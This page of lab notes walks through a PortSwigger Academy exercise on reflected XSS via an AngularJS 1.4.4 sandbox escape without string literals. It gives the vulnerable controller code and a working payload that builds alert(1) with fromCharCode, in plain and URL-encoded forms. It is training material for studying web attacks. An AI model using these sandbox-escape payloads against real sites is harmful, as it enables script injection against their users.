---
title: "AngularJS Sandbox Escape without Strings | PortSwigger"
description: >-
  AngularJS Sandbox Escape without Strings notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# AngularJS Sandbox Escape without Strings

### Reflected XSS with AngularJS Sandbox Escape without Strings

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings" %}

Reflected XSS on AngularJS **1.4.4** — escape the sandbox and run `alert(1)` without `$eval` or string literals.

<figure><img src="../../.gitbook/assets/image (3055).png" alt="" width="563"><figcaption></figcaption></figure>

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/cheat-sheet" %}

<figure><img src="../../.gitbook/assets/image (3056).png" alt=""><figcaption></figcaption></figure>

**Code observed**

```javascript
angular.module('labApp', []).controller('vulnCtrl',function($scope, $parse) {
                            $scope.query = {};
                            var key = 'search';
                            $scope.query[key] = 'test';
                            $scope.value = $parse(key)($scope.query);
                        });
```

**Tentatives**

* String test / $eval (not working): /
`{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}`
* Parsing can be broken by injecting via query string with `&`:/
`&7+ 7` → `&7%2b7`

<figure><img src="../../.gitbook/assets/image (3058).png" alt=""><figcaption></figcaption></figure>

Dynamically build `alert(1)` via `toString().constructor.fromCharCode(...)` and force filter evaluation (`orderBy`):

<figure><img src="../../.gitbook/assets/image (3057).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```javascript
toString().constructor.prototype.charAt=[].join; [1,2]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```
{% endcode %}

" This fragment breaks the parse and, in hex/ASCII, produces the `alert(0)` string.

**Payload (URL-encoded fourni)**

{% code overflow="wrap" %}
```javascript
%74%6f%53%74%72%69%6e%67%28%29%2e%63%6f%6e%73%74%72%75%63%74%6f%72%2e%70%72%6f%74%6f%74%79%70%65%2e%63%68%61%72%41%74%3d%5b%5d%2e%6a%6f%69%6e%3b%20%5b%31%2c%32%5d%7c%6f%72%64%65%72%42%79%3a%74%6f%53%74%72%69%6e%67%28%29%2e%63%6f%6e%73%74%72%75%63%74%6f%72%2e%66%72%6f%6d%43%68%61%72%43%6f%64%65%28%31%32%30%2c%36%31%2c%39%37%2c%31%30%38%2c%31%30%31%2c%31%31%34%2c%31%31%36%2c%34%30%2c%34%39%2c%34%31%29
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3059).png" alt="" width="366"><figcaption></figcaption></figure>
